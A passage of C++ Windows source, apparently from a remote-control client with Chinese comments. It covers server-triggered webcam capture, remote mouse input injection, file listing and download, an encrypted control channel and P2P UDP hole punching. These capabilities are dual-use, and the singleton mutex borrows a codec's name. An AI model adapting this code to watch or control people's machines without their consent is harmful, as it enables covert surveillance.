int GetFileInfo(int index,FILE_INFO* info);

extern "C" __declspec(dllexport)
int StartRecvThread(void);

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int IsRecording(void);

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int StartRecordEx(const char* filename,int mode,int net_mode,const char* net_addr,USHORT net_port);

//全局互斥体
static BOOL CheckSingleInstance()
{
    g_hSingleton = CreateMutexA(NULL,FALSE,"Global\\OpenH264_Client_Singleton");
    if(!g_hSingleton)
        return FALSE;
    if(GetLastError() == ERROR_ALREADY_EXISTS)
    {
        return FALSE;
    }
    return TRUE;
}

//结构体
typedef struct _FILE_INFO
{
    char name[MAX_PATH];
    char fullPath[MAX_PATH];
    DWORD attributes;
    unsigned long long size;
    char date[64];
    int isDirectory;
} FILE_INFO;

static std::vector<FILE_INFO> g_fileList;
static CRITICAL_SECTION g_file_cs;

struct DownloadConnContext {
    SOCKET socket;
    int taskId;
    char localPath[MAX_PATH];
    char remotePath[MAX_PATH];
    FILE* fp;
    unsigned long long fileSize;
    unsigned long long recvSize;
    int partIndex;
    int partCount;
    unsigned long long startOffset;
    unsigned long long endOffset;
    unsigned long long resumeOffset;
    BOOL finished;
    HANDLE thread;
    CRITICAL_SECTION cs;
    DownloadConnContext()
    {
        socket = INVALID_SOCKET;
        taskId = 0;
        fp = NULL;
        fileSize = 0;
        recvSize = 0;
        partIndex = 0;
        partCount = 1;
        startOffset = 0;
        endOffset = 0;
        resumeOffset = 0;
        finished = FALSE;
        thread = NULL;
        InitializeCriticalSection(&cs);
    }
    ~DownloadConnContext() {
        DeleteCriticalSection(&cs);
    }
};

// 下载连接映射表
static std::map<int, DownloadConnContext*> g_downloadConns;
static CRITICAL_SECTION g_csDownloadConn;

//格式化时间
static void FormatFileTime(const FILETIME* ft,char* buf,int cchBuf)
{
    SYSTEMTIME stUTC;
    SYSTEMTIME stLocal;
    FileTimeToSystemTime(ft,&stUTC);
    SystemTimeToTzSpecificLocalTime(NULL,&stUTC,&stLocal);
    sprintf(buf,"%04d-%02d-%02d %02d:%02d:%02d",stLocal.wYear,stLocal.wMonth,stLocal.wDay,stLocal.wHour,stLocal.wMinute,stLocal.wSecond);
}

static void StopCamera(void)
{
    if(!g_cameraStarted)
        return;
    Camera_Stop();
    Camera_Uninit();
    EnterCriticalSection(&g_camera_cs);
    if(g_cameraRawBuffer)
    {
        free(g_cameraRawBuffer);
        g_cameraRawBuffer = NULL;
    }
    g_cameraBufferSize = 0;
    g_cameraWidth = 0;
    g_cameraHeight = 0;
    g_cameraFrameReady = FALSE;
    LeaveCriticalSection(&g_camera_cs);
    g_cameraStarted = FALSE;
}

static int StartCamera(void)
{
    LogDebug("服务端开启摄像头");
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    if(g_cameraStarted)
        return 1;
    if(!Camera_Init())
        return -11;
    if(!Camera_HasCamera())
        return -12;
    int modeCount = Camera_GetModeCount();
    LogDebug("摄像头模式枚举: 可用 %d 种模式", modeCount);
    if(modeCount <= 0)
    {
        LogDebug("StartCamera: 无可用模式");
        Camera_Uninit();
        return -12;
    }
    for(int i = 0; i < modeCount; i++)
    {
        CAMERA_MODE_INFO info;
        Camera_GetMode(i, &info);
    }
    LogDebug("摄像头模式枚举完成");
    SetCameraFrameCallback(OnCameraFrame);
    LogDebug("在 Camera_Start 之前调用 SetMode %ux%u@%u %s",g_cameraModeWidth,g_cameraModeHeight,g_cameraModeFPS,g_cameraSubtype);
    BOOL modeRet = Camera_SetMode(g_cameraModeWidth, g_cameraModeHeight, g_cameraModeFPS,g_cameraSubtype);
    if(!modeRet)
    {
        LogDebug("警告: SetMode 失败，正在尝试默认回退方案...");
        CAMERA_MODE_INFO fallback;
        if(Camera_GetMode(0, &fallback))
        {
            LogDebug("回退至模式 0: %ux%u@%u %s",fallback.width,fallback.height,fallback.fps,fallback.subtype);
            g_cameraModeWidth  = fallback.width;
            g_cameraModeHeight = fallback.height;
            g_cameraModeFPS    = fallback.fps;
            modeRet = Camera_SetMode(fallback.width, fallback.height, fallback.fps,fallback.subtype);
        }
        if(!modeRet)
        {
            LogDebug("StartCamera: SetMode 完全失败");
            Camera_Uninit();
            return -14;
        }
    }
    LogDebug("SetMode 成功");
    if(!Camera_Start())
    {
        LogDebug("StartCamera: Camera_Start() 失败");
        Camera_Uninit();
        return -13;
    }
    g_cameraStarted = TRUE;
    LogDebug("StartCamera: 成功 %ux%u@%u",g_cameraModeWidth,g_cameraModeHeight,g_cameraModeFPS);
    return 1;
}

static BOOL ConnectWithTimeout(SOCKET s,const sockaddr* addr,int addrLen,DWORD timeoutMs)
{
    u_long nonBlocking = 1;
    if (ioctlsocket(s,FIONBIO,&nonBlocking) != 0)
    {
        return FALSE;
    }
    int ret = connect(s,addr,addrLen
    );
    if (ret == SOCKET_ERROR)
    {
        int err = WSAGetLastError();
        if (err != WSAEWOULDBLOCK && err != WSAEINPROGRESS)
        {
            nonBlocking = 0;
            ioctlsocket(s, FIONBIO, &nonBlocking);
            return FALSE;
        }
        fd_set writeSet;
        fd_set errorSet;
        FD_ZERO(&writeSet);
        FD_ZERO(&errorSet);
        FD_SET(s, &writeSet);
        FD_SET(s, &errorSet);
        timeval tv;
        tv.tv_sec =timeoutMs / 1000;
        tv.tv_usec =(timeoutMs % 1000) * 1000;
        ret = select(0,NULL,&writeSet,&errorSet,&tv);
        if (ret <= 0)
        {
            nonBlocking = 0;
            ioctlsocket(s, FIONBIO, &nonBlocking);
            return FALSE;
        }
        int soError = 0;
        int len = sizeof(soError);
        getsockopt(s,SOL_SOCKET,SO_ERROR,(char*)&soError,&len);
        if (soError != 0)
        {
            nonBlocking = 0;
            ioctlsocket(s, FIONBIO, &nonBlocking);
            return FALSE;
        }
    }
    nonBlocking = 0;
    ioctlsocket(s,FIONBIO,&nonBlocking);
    return TRUE;
}

static BOOL NetInit(const char* addr, USHORT port)
{
    WSADATA wsaData;
    if(WSAStartup(MAKEWORD(2, 2), &wsaData) != 0)
    {
        return FALSE;
    }
    g_net_socket = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if(g_net_socket == INVALID_SOCKET)
    {
        WSACleanup();
        return FALSE;
    }
    struct sockaddr_in serverAddr;
    memset(&serverAddr, 0, sizeof(serverAddr));
    serverAddr.sin_family = AF_INET;
    serverAddr.sin_port = htons(port);
    serverAddr.sin_addr.s_addr = inet_addr(addr);
    if(!ConnectWithTimeout(g_net_socket,(struct sockaddr*)&serverAddr,sizeof(serverAddr),3000))
    {
        closesocket(g_net_socket);
        g_net_socket = INVALID_SOCKET;
        WSACleanup();
        return FALSE;
    }
    /* 第2层：TCP 连接建立后先做加密握手（X25519 临时密钥 + 固定 Ed25519 服务端身份公钥验签）。
       握手失败直接断开，绝不允许降级回明文/XOR 协议，防止假服务端或中间人。 */
    wire_session_clear(&g_wireSession);
    {
        char wireErr[128] = {0};
        if(!wire_client_handshake(g_net_socket, g_wire_server_public_key, &g_wireSession, wireErr, sizeof(wireErr)))
        {
            LogDebug("控制通道加密握手失败=%s（服务端需同步升级，旧版服务端/假服务端会被拒绝）", wireErr);
            wire_session_clear(&g_wireSession);
            closesocket(g_net_socket);
            g_net_socket = INVALID_SOCKET;
            WSACleanup();
            return FALSE;
        }
        LogDebug("控制通道加密握手成功：X25519+Ed25519 验签，XSalsa20-Poly1305 会话加密");
    }
    int bufSize = 65536;
    setsockopt(g_net_socket, SOL_SOCKET, SO_SNDBUF, (char*)&bufSize, sizeof(bufSize));
    g_net_connected = TRUE;
    LogDebug("网络连接成功=%s:%d OK",addr ? addr : "",(int)port);
    return TRUE;
}

// ============================================
// 鼠标操作执行
// ============================================
static void ExecuteMouseMove(int x, int y)
{
    INPUT input = {0};
    input.type = INPUT_MOUSE;
    input.mi.dwFlags = MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE;
    input.mi.dx = (x * 65535) / GetSystemMetrics(SM_CXSCREEN);
    input.mi.dy = (y * 65535) / GetSystemMetrics(SM_CYSCREEN);
    SendInput(1, &input, sizeof(INPUT));
}

static void ExecuteMouseClick(int x, int y, DWORD downFlag, DWORD upFlag, const char* buttonName)
{
    ExecuteMouseMove(x, y);
    Sleep(10);    
    INPUT input = {0};
    input.type = INPUT_MOUSE;
    input.mi.dwFlags = downFlag;
    SendInput(1, &input, sizeof(INPUT));    
    Sleep(50);  
    input.mi.dwFlags = upFlag;
    SendInput(1, &input, sizeof(INPUT));    
}

static void ExecuteMouseLeftClick(int x, int y)
{
    ExecuteMouseClick(x, y, MOUSEEVENTF_LEFTDOWN, MOUSEEVENTF_LEFTUP, "左键");
}

static void ExecuteMouseMiddleClick(int x, int y)
{
    ExecuteMouseClick(x, y, MOUSEEVENTF_MIDDLEDOWN, MOUSEEVENTF_MIDDLEUP, "中键");
}

static void ExecuteMouseRightClick(int x, int y)
{
    ExecuteMouseClick(x, y, MOUSEEVENTF_RIGHTDOWN, MOUSEEVENTF_RIGHTUP, "右键");
}

static void ExecuteMouseWheel(int x, int y, short delta)
{
    ExecuteMouseMove(x, y);
    Sleep(10);
    INPUT input = {0};
    input.type = INPUT_MOUSE;
    input.mi.dwFlags = MOUSEEVENTF_WHEEL;
    input.mi.mouseData = delta;
    SendInput(1, &input, sizeof(INPUT));
}

static void NetCleanup()
{
    g_net_connected = FALSE;
    wire_session_clear(&g_wireSession);
    if(g_net_socket != INVALID_SOCKET)
    {
        closesocket(g_net_socket);
        g_net_socket = INVALID_SOCKET;
    }
    WSACleanup();
}

static void XorBuffer(BYTE* p,int len)
{
    for(int i=0;i<len;i++)
    {
        p[i] ^= XOR_KEY;
    }
}

static BOOL SendAll(SOCKET s,const char* buf,int len)
{
    int total = 0;
    while(total < len)
    {
        int ret = send(s,buf + total,len - total,0);
        if(ret <= 0)
        {
            if(ret <= 0)
            {
                return FALSE;
            }
            return FALSE;
        }
        total += ret;
    }
    return TRUE;
}

/* 收包超时：空闲时允许长时间没有数据，但一个帧一旦开始接收就必须在限定时间内收齐。
   原来 RecvAll 没有任何超时，服务端只写出半个帧时接收线程会永久卡在 recv()，
   只能等 90 秒心跳超时才有反应，表现出来就是客户端“假死”。 */
#define RECV_IDLE_TIMEOUT_MS  (90*1000)
#define RECV_FRAME_TIMEOUT_MS (5*1000)

static BOOL RecvAllEx(SOCKET s,char* buf,int len,int timeoutMs)
{
    int total = 0;
    while(total < len)
    {
        if(timeoutMs > 0)
        {
            DWORD t = (DWORD)timeoutMs;
            setsockopt(s,SOL_SOCKET,SO_RCVTIMEO,(char*)&t,sizeof(t));
        }
        int ret = recv(s,buf + total,len - total,0);
        if(ret <= 0)
        {
            return FALSE;
        }
        total += ret;
    }
    return TRUE;
}

static BOOL RecvAll(SOCKET s,char* buf,int len)
{
    return RecvAllEx(s,buf,len,0);
}
/* 第2层：控制通道发包
   明文 = [cmd(2字节大端)][payload]
   密文 = XSalsa20-Poly1305(明文)，每方向独立密钥 + 递增计数器 nonce
   线上格式 = [4字节大端 密文长度 sealedLen][sealedLen 字节密文]
   sealedLen = 2 + payloadLen + 16(认证标签)，命令号也一起加密并受完整性保护。 */
static BOOL SendPacket(WORD cmd,const BYTE* payload,DWORD payloadLen)
{
    BOOL result = FALSE;
    if(!g_wireSession.initialized)
    {
        LogDebug("控制通道尚未完成加密握手，拒绝发送 cmd=%u",(unsigned)cmd);
        return FALSE;
    }
    if(payloadLen > MAX_MESSAGE_SIZE || (payloadLen > 0 && !payload))
        return FALSE;
    EnterCriticalSection(&g_sendCs);
    do
    {
        DWORD plainLen = sizeof(WORD) + payloadLen;
        DWORD sealedLen = wire_sealed_len(plainLen);
        BYTE* frame = (BYTE*)malloc(4 + sealedLen);
        if(!frame)
            break;
        BYTE* plain = frame + 4;
        WORD netCmd = htons(cmd);
        memcpy(plain, &netCmd, sizeof(WORD));
        if(payloadLen > 0)
            memcpy(plain + sizeof(WORD), payload, payloadLen);
        /* wire_seal_packet 先把明文拷到内部缓冲区再写输出，这里输出和明文同址是安全的 */
        if(wire_seal_packet(&g_wireSession, plain, plainLen, plain, sealedLen) != 0)
        {
            free(frame);
            LogDebug("控制包加密失败 cmd=%u",(unsigned)cmd);
            break;
        }
        DWORD netLen = htonl(sealedLen);
        memcpy(frame, &netLen, 4);
        BOOL ok = SendAll(g_net_socket, (const char*)frame, (int)(4 + sealedLen));
        free(frame);
        if(ok)
            result = TRUE;
    } while(0);
    LeaveCriticalSection(&g_sendCs);
    return result;
}

static BOOL RecvPacket(WORD* cmd,BYTE** payload,DWORD* payloadLen)
{
    *cmd = 0;
    *payload = NULL;
    *payloadLen = 0;
    if(!g_wireSession.initialized)
    {
        LogDebug("控制通道尚未完成加密握手，拒绝接收");
        return FALSE;
    }
    DWORD netLen;
    if(!RecvAllEx(g_net_socket,(char*)&netLen,4,RECV_IDLE_TIMEOUT_MS))
    {
        return FALSE;
    }
    DWORD sealedLen = ntohl(netLen);
    if(sealedLen < WIRE_TAG_BYTES + sizeof(WORD))
    {
        LogDebug("收到非法加密包长度=%u，判定连接已不同步",sealedLen);
        return FALSE;
    }
    if(sealedLen > MAX_MESSAGE_SIZE + sizeof(WORD) + WIRE_TAG_BYTES)
    {
        LogDebug("收到非法包长度=%u，判定连接已不同步",sealedLen);
        return FALSE;
    }
    BYTE* sealed = (BYTE*)malloc(sealedLen);
    if(!sealed)
        return FALSE;
    if(!RecvAllEx(g_net_socket,(char*)sealed,sealedLen,RECV_FRAME_TIMEOUT_MS))
    {
        free(sealed);
        return FALSE;
    }
    DWORD plainLen = sealedLen - WIRE_TAG_BYTES;
    BYTE* plain = (BYTE*)malloc(plainLen);
    if(!plain)
    {
        free(sealed);
        return FALSE;
    }
    if(wire_open_packet(&g_wireSession, sealed, sealedLen, plain, plainLen) != 0)
    {
        free(sealed);
        free(plain);
        LogDebug("控制包完整性/解密校验失败（数据被篡改或密钥不同步），断开连接");
        return FALSE;
    }
    free(sealed);
    WORD netCmd;
    memcpy(&netCmd, plain, sizeof(WORD));
    *cmd = ntohs(netCmd);
    DWORD outLen = plainLen - sizeof(WORD);
    *payloadLen = outLen;
    if(outLen > 0)
    {
        *payload = (BYTE*)malloc(outLen);
        if(!(*payload))
        {
            free(plain);
            return FALSE;
        }
        memcpy(*payload, plain + sizeof(WORD), outLen);
    }
    free(plain);
    return TRUE;
}
static BOOL P2PUdpSendRaw(const P2P_PEER& peer,WORD type,const void* data,DWORD dataLen)
{
    if(g_p2pUdpSocket ==INVALID_SOCKET)
    {
        return FALSE;
    }
    if(g_p2pSelfId == 0)
    {
        return FALSE;
    }
    if(peer.ip[0] == 0 || peer.udpPort == 0)
    {
        LogDebug("P2P UDP 发送跳过 peer=%llu endpoint=%s:%u",peer.clientId,peer.ip,peer.udpPort);
        return FALSE;
    }
    if(dataLen > 4096)
        return FALSE;
    P2P_UDP_HEADER hdr;
    ZeroMemory(&hdr,sizeof(hdr));
    hdr.magic =P2P_MAGIC;
    hdr.version =1;
    hdr.type =type;
    hdr.senderId =g_p2pSelfId;
    hdr.targetId =peer.clientId;
    hdr.seq =(DWORD)InterlockedIncrement(&g_p2pSeq);
    hdr.payloadLen =dataLen;
    std::vector<BYTE> packet(sizeof(hdr) +dataLen);
    memcpy(packet.data(),&hdr,sizeof(hdr));
    if(dataLen && data)
    {
        memcpy(packet.data() +sizeof(hdr),data,dataLen);
    }
    sockaddr_in to;
    ZeroMemory(&to,sizeof(to));
    to.sin_family =AF_INET;
    to.sin_port =htons(peer.udpPort);
    to.sin_addr.s_addr =inet_addr(peer.ip);
    int ret =sendto(g_p2pUdpSocket,(const char*)packet.data(),(int)packet.size(),0,(sockaddr*)&to,sizeof(to));
    if(ret ==(int)packet.size())
    {
        LogDebug("发送P2PUDP数据包，类型=%u 序号=%u self=%llu target=%llu -> %s:%u",type,hdr.seq,g_p2pSelfId,peer.clientId,peer.ip,peer.udpPort);
        return TRUE;
    }
    LogDebug("P2P UDP 发送失败 type=%u target=%llu endpoint=%s:%u err=%d",type,peer.clientId,peer.ip,peer.udpPort,WSAGetLastError());
    return FALSE;
}

static void GetP2PAccount(P2P_CLIENT_ID id,char* out,int outSize)
{
    if(!out || outSize <= 0)
        return;
    out[0] = 0;
    EnterCriticalSection(&g_p2pCs);
    for(size_t i = 0;i < g_p2pClients.size();i++)
    {
        if(g_p2pClients[i].clientId == id)
        {
            strncpy(out,g_p2pClients[i].account,outSize - 1);
            out[outSize - 1] = 0;
            break;
        }
    }
    LeaveCriticalSection(&g_p2pCs);
}

static BOOL SendP2PEndpointRequest(P2P_CLIENT_ID targetId)
{
    if(targetId == 0)
    {
        return FALSE;
    }
    if(!g_net_connected)
    {
        return FALSE;
    }
    if(!InterlockedCompareExchange(&g_p2pRegistered,0,0))
    {
        return FALSE;
    }
    P2P_ENDPOINT_REQUEST req;
    ZeroMemory(&req,sizeof(req));
    req.targetId = targetId;
    req.udpPort = g_p2pUdpPort;
    LogDebug("P2P 端点请求发送 target=%llu localPort=%u",targetId,g_p2pUdpPort);
    return SendPacket(CMD_P2P_ENDPOINT_REQ,(BYTE*)&req,sizeof(req));
}

//P2P聊天UDP线程
static DWORD WINAPI P2PUdpRecvThread(LPVOID)
{
    BYTE buf[8192];
    while(InterlockedCompareExchange(&g_p2pUdpRunning,0,0))
    {
        sockaddr_in from;
        ZeroMemory(&from,sizeof(from));
        int fromLen =sizeof(from);
        int n =recvfrom(g_p2pUdpSocket,(char*)buf,sizeof(buf),0,(sockaddr*)&from,&fromLen);
        if(n == SOCKET_ERROR)
        {
            int err = WSAGetLastError();
            if(err == WSAETIMEDOUT || err == WSAEWOULDBLOCK)
            {
                continue;
            }
            if(!InterlockedCompareExchange(&g_p2pUdpRunning,0,0))
            {
                break;
            }
            static DWORD s_lastErrorLogTick = 0;
            static int   s_lastError = 0;
            DWORD now = GetTickCount();
            if(err != s_lastError ||
            now - s_lastErrorLogTick >= 1000)
            {
                LogDebug("P2P UDP 接收失败 err=%d", err);
                s_lastError = err;
                s_lastErrorLogTick = now;
            }
            Sleep(50);
            continue;
        }
        if(n ==sizeof(P2P_COORD_PACKET))
        {
            P2P_COORD_PACKET coord;
            memcpy(&coord,buf,sizeof(coord));
            if(coord.magic == P2P_COORD_MAGIC &&
            coord.version == P2P_COORD_VERSION &&
            coord.type == P2P_COORD_REGISTER_ACK &&
            coord.clientId == g_p2pSelfId)
            {
                InterlockedExchange(&g_p2pRegistered,1);
                LogDebug("P2P 注册确认 self=%llu token=%u from=%s:%u",g_p2pSelfId,coord.token,inet_ntoa(from.sin_addr),ntohs(from.sin_port));
                LONGLONG pending =InterlockedExchange64(&g_p2pPendingTargetId,0);
                if(pending != 0)
                {
                    P2P_CLIENT_ID targetId =(P2P_CLIENT_ID)pending;
                    LogDebug("P2P 注册就绪 -> 发送待处理端点 target=%llu", targetId);
                    SendP2PEndpointRequest(targetId);
                }
                continue;
            }
        }
        if(n <(int)sizeof(P2P_UDP_HEADER))
        {
            continue;
        }
        P2P_UDP_HEADER hdr;
        memcpy(&hdr,buf,sizeof(hdr));
        if(hdr.magic != P2P_MAGIC)
            continue;
        if(hdr.version != 1)
            continue;
        if(hdr.senderId == 0)
            continue;
        if(hdr.targetId !=g_p2pSelfId)
        {
            LogDebug("P2P UDP 丢弃：目标错误 sender=%llu target=%llu self=%llu",hdr.senderId,hdr.targetId,g_p2pSelfId);
            continue;
        }
        if(hdr.payloadLen >(DWORD)(n -sizeof(P2P_UDP_HEADER)))
        {
            continue;
        }
        LogDebug("P2P UDP 接收 type=%u seq=%u sender=%llu from=%s:%u",
            hdr.type,
            hdr.seq,
            hdr.senderId,
            inet_ntoa(from.sin_addr),
            ntohs(from.sin_port)
        );
        P2P_PEER peerCopy;
        ZeroMemory(&peerCopy,sizeof(peerCopy));
        BOOL peerFound = FALSE;
        EnterCriticalSection(&g_p2pPeerCs);
        auto it = g_p2pPeers.find(hdr.senderId);
        if(it != g_p2pPeers.end())
        {
            strncpy(it->second.ip,inet_ntoa(from.sin_addr),sizeof(it->second.ip) - 1);
            it->second.ip[sizeof(it->second.ip) - 1] = '\0';
            it->second.udpPort =ntohs(from.sin_port);
            it->second.lastSeen =GetTickCount();
            if(hdr.type == P2P_TYPE_ACK || hdr.type == P2P_TYPE_CHAT)
            {
                it->second.connected = TRUE;
            }
            peerCopy = it->second;
            peerFound = TRUE;
        }
        else if(hdr.type == P2P_TYPE_HELLO)
        {
            P2P_PEER newPeer;
            ZeroMemory(&newPeer,sizeof(newPeer));
            newPeer.clientId =hdr.senderId;
            strncpy(newPeer.ip,inet_ntoa(from.sin_addr),sizeof(newPeer.ip) - 1);
            newPeer.ip[sizeof(newPeer.ip) - 1] = '\0';
            newPeer.udpPort =ntohs(from.sin_port);
            newPeer.lastSeen =GetTickCount();
            newPeer.connected = FALSE;
            newPeer.punching = FALSE;
            newPeer.punchStartTick = 0;
            newPeer.lastPunchTick = 0;
            g_p2pPeers[newPeer.clientId] = newPeer;
            peerCopy = newPeer;
            peerFound = TRUE;
        }
        LeaveCriticalSection(&g_p2pPeerCs);
        if(hdr.type == P2P_TYPE_HELLO)
        {
            if(peerFound)
            {
                LogDebug("P2P HELLO 接收 peer=%llu from=%s:%u",
                    hdr.senderId,
                    peerCopy.ip,
                    peerCopy.udpPort
                );
                P2PUdpSendRaw(peerCopy,P2P_TYPE_ACK,NULL,0);
            }
            continue;
        }
        if(hdr.type ==P2P_TYPE_ACK)
        {
            EnterCriticalSection(&g_p2pPeerCs);
            auto ackIt =g_p2pPeers.find(hdr.senderId);
            if(ackIt !=g_p2pPeers.end())
            {
                ackIt->second.connected =TRUE;
                ackIt->second.lastSeen =GetTickCount();
            }
            LeaveCriticalSection(&g_p2pPeerCs);
            LogDebug("P2P 直连成功 peer=%llu endpoint=%s:%u",hdr.senderId,inet_ntoa(from.sin_addr),ntohs(from.sin_port));
            continue;
        }
        if(hdr.type ==P2P_TYPE_CHAT)
        {
            if(hdr.payloadLen == 0 || hdr.payloadLen > 4096)
            {
                continue;
            }
            P2P_CHAT_MESSAGE msg;
            ZeroMemory(&msg,sizeof(msg));
            msg.senderId =hdr.senderId;
            GetP2PAccount(hdr.senderId,msg.senderAccount,sizeof(msg.senderAccount));
            if(msg.senderAccount[0] ==0)
            {
                strcpy(msg.senderAccount,"未知用户");
            }
            memcpy(msg.text,buf +sizeof(P2P_UDP_HEADER),hdr.payloadLen);
            msg.text[hdr.payloadLen] ='\0';
            EnterCriticalSection(&g_p2pMsgCs);
            while(g_p2pMessages.size()>= 500)
            {
                g_p2pMessages.pop();
            }
            g_p2pMessages.push(msg);
            LeaveCriticalSection(&g_p2pMsgCs);
            LogDebug("P2P 直连消息接收 sender=%llu len=%u",hdr.senderId,hdr.payloadLen);
            if(g_p2pNotifyWnd && IsWindow(g_p2pNotifyWnd))
            {
                PostMessage(g_p2pNotifyWnd,WM_P2P_CHAT_MESSAGE,0,0);
            }
            continue;
        }
    }
    LogDebug("P2P UDP 接收线程退出");
    return 0;
}

//启动 P2P UDP socket
static BOOL StartP2PUdp()
{
    if(g_p2pUdpSocket != INVALID_SOCKET)
        return TRUE;
    g_p2pUdpSocket =socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if(g_p2pUdpSocket == INVALID_SOCKET)
        return FALSE;
    sockaddr_in addr;
    ZeroMemory(&addr, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;
    addr.sin_port = 0;
    if(bind(g_p2pUdpSocket,(sockaddr*)&addr,sizeof(addr)) == SOCKET_ERROR)
    {
        closesocket(g_p2pUdpSocket);
        g_p2pUdpSocket = INVALID_SOCKET;
        return FALSE;
    }
    int len = sizeof(addr);
    if(getsockname(g_p2pUdpSocket,(sockaddr*)&addr,&len) == SOCKET_ERROR)
    {
        closesocket(g_p2pUdpSocket);
        g_p2pUdpSocket = INVALID_SOCKET;
        return FALSE;
    }
    g_p2pUdpPort =ntohs(addr.sin_port);
    DWORD timeout = 500;
    setsockopt(g_p2pUdpSocket,SOL_SOCKET,SO_RCVTIMEO,(char*)&timeout,sizeof(timeout));
    LogDebug("P2P UDP 绑定端口 port=%u", g_p2pUdpPort);
    return TRUE;
}

//P2P REGISTER
static BOOL SendP2PRegister()
{
    if(g_p2pUdpSocket ==INVALID_SOCKET)
    {
        return FALSE;
    }
    if(g_p2pSelfId == 0)
    {
        return FALSE;
    }
    P2P_COORD_PACKET pkt;
    ZeroMemory(&pkt,sizeof(pkt));
    pkt.magic =P2P_COORD_MAGIC;
    pkt.version =P2P_COORD_VERSION;
    pkt.type =P2P_COORD_REGISTER;
    pkt.clientId =g_p2pSelfId;
    pkt.token =(DWORD)InterlockedIncrement(&g_p2pRegisterToken);
    int ret =sendto(g_p2pUdpSocket,(const char*)&pkt,sizeof(pkt),0,(sockaddr*)&g_p2pCoordServerAddr,sizeof(g_p2pCoordServerAddr));
    if(ret != sizeof(pkt))
    {
        LogDebug("P2P 注册发送失败 err=%d", WSAGetLastError());
        return FALSE;
    }
    LogDebug("P2P 注册发送 self=%llu localPort=%u token=%u server=%s:%u",
        g_p2pSelfId,g_p2pUdpPort,pkt.token,inet_ntoa(g_p2pCoordServerAddr.sin_addr),ntohs(g_p2pCoordServerAddr.sin_port)
    );
    return TRUE;
}

//启动 UDP P2P收包线程
static BOOL EnsureP2PStarted()
{
    if(!StartP2PUdp())
        return FALSE;
    if(!g_p2pUdpRunning)
    {
        g_p2pUdpRunning = 1;
        g_p2pUdpThread =CreateThread(NULL,0,P2PUdpRecvThread,NULL,0,NULL);
        if(!g_p2pUdpThread)
        {
            g_p2pUdpRunning = 0;
            return FALSE;
        }
    }
    return TRUE;
}

static BOOL RequestP2PEndpoint(P2P_CLIENT_ID targetId)
{
    if(targetId == 0)
    {
        return FALSE;
    }
    if(!g_net_connected)
    {
        return FALSE;
    }
    if(!EnsureP2PStarted())
    {
        return FALSE;
    }
    if(InterlockedCompareExchange(&g_p2pRegistered,0,0))
    {
        return SendP2PEndpointRequest(targetId);
    }
    InterlockedExchange64(&g_p2pPendingTargetId,(LONGLONG)targetId);
    LogDebug("P2P 端点等待注册 target=%llu", targetId);
    if(!SendP2PRegister())
    {
        LogDebug("P2P 注册发送失败，请求目标 target=%llu",targetId);
        return FALSE;
    }
    return TRUE;
}

static DWORD WINAPI P2PPunchThread(LPVOID lpParam)
{
    P2P_PUNCH_CONTEXT* ctx =(P2P_PUNCH_CONTEXT*)lpParam;
    if(!ctx)
    {
        return 0;
    }
    P2P_CLIENT_ID targetId =ctx->targetId;
    LONG myGeneration =ctx->generation;
    delete ctx;
    ctx = NULL;
    const DWORD PUNCH_TIMEOUT_MS     = 5000;
    const DWORD HELLO_INTERVAL_MS    = 200;
    const DWORD REFRESH_ENDPOINT_MS  = 2000;
    DWORD startTick = GetTickCount();
    DWORD lastHelloTick = 0;
    BOOL endpointRefreshed = FALSE;
    LogDebug("P2P 打洞开始 target=%llu", targetId);
    while(InterlockedCompareExchange(&g_p2pUdpRunning,0,0))
    {
        if(InterlockedCompareExchange(&g_p2pSessionGeneration,0,0) != myGeneration)
        {
            break;
        }
        DWORD now = GetTickCount();
        if(now - startTick >= PUNCH_TIMEOUT_MS)
        {
            break;
        }
        P2P_PEER peer;
        ZeroMemory(&peer,sizeof(peer));
        BOOL found = FALSE;
        BOOL connected = FALSE;
        EnterCriticalSection(&g_p2pPeerCs);
        auto it = g_p2pPeers.find(targetId);
        if(it != g_p2pPeers.end())
        {
            connected = it->second.connected;
            if(it->second.ip[0] != 0 &&
               it->second.udpPort != 0)
            {
                peer = it->second;
                found = TRUE;
            }
        }
        LeaveCriticalSection(&g_p2pPeerCs);
        if(connected)
        {
            LogDebug("P2P 打洞成功 target=%llu", targetId);
            break;
        }
        if(found)
        {
            if(lastHelloTick == 0 || now - lastHelloTick >= HELLO_INTERVAL_MS)
            {
                P2PUdpSendRaw(peer,P2P_TYPE_HELLO,NULL,0);
                lastHelloTick = now;
            }
        }
        if(!endpointRefreshed && now - startTick >= REFRESH_ENDPOINT_MS)
        {
            endpointRefreshed = TRUE;
            if(g_net_connected)
            {
                LogDebug("P2P 打洞刷新端点 target=%llu", targetId);
                RequestP2PEndpoint(targetId);
            }
        }
        Sleep(20);
    }
    BOOL finalConnected = FALSE;
    EnterCriticalSection(&g_p2pPeerCs);
    auto finalIt = g_p2pPeers.find(targetId);
    if(finalIt != g_p2pPeers.end())
    {
        finalConnected =finalIt->second.connected;
        finalIt->second.punching = FALSE;
        finalIt->second.lastPunchTick =GetTickCount();
    }
    LeaveCriticalSection(&g_p2pPeerCs);
    if (finalConnected)
    {
        LogDebug("P2P 打洞完成，已连接 target=%llu", targetId);
    }
    else
    {
        LogDebug("P2P 打洞超时 target=%llu", targetId);
    }
    InterlockedDecrement(&g_p2pPunchThreadCount);
    return 0;
}

static void StartP2PPunch(P2P_CLIENT_ID targetId)
{
    BOOL shouldStart = FALSE;
    EnterCriticalSection(&g_p2pPeerCs);
    auto it = g_p2pPeers.find(targetId);
    if(it != g_p2pPeers.end())
    {
        if(!it->second.connected && !it->second.punching)
        {
            it->second.punching = TRUE;
            it->second.punchStartTick = GetTickCount();
            it->second.lastPunchTick = 0;
            shouldStart = TRUE;
        }
    }
    LeaveCriticalSection(&g_p2pPeerCs);
    if(!shouldStart)
    {
        return;
    }
    P2P_PUNCH_CONTEXT* ctx =new P2P_PUNCH_CONTEXT;
    if(!ctx)
    {
        // 内存申请失败，恢复 punching ״̬
        EnterCriticalSection(&g_p2pPeerCs);
        auto failIt = g_p2pPeers.find(targetId);
        if(failIt != g_p2pPeers.end())
        {
            failIt->second.punching = FALSE;
        }
        LeaveCriticalSection(&g_p2pPeerCs);
        LogDebug("P2P 打洞分配上下文失败 target=%llu", targetId);
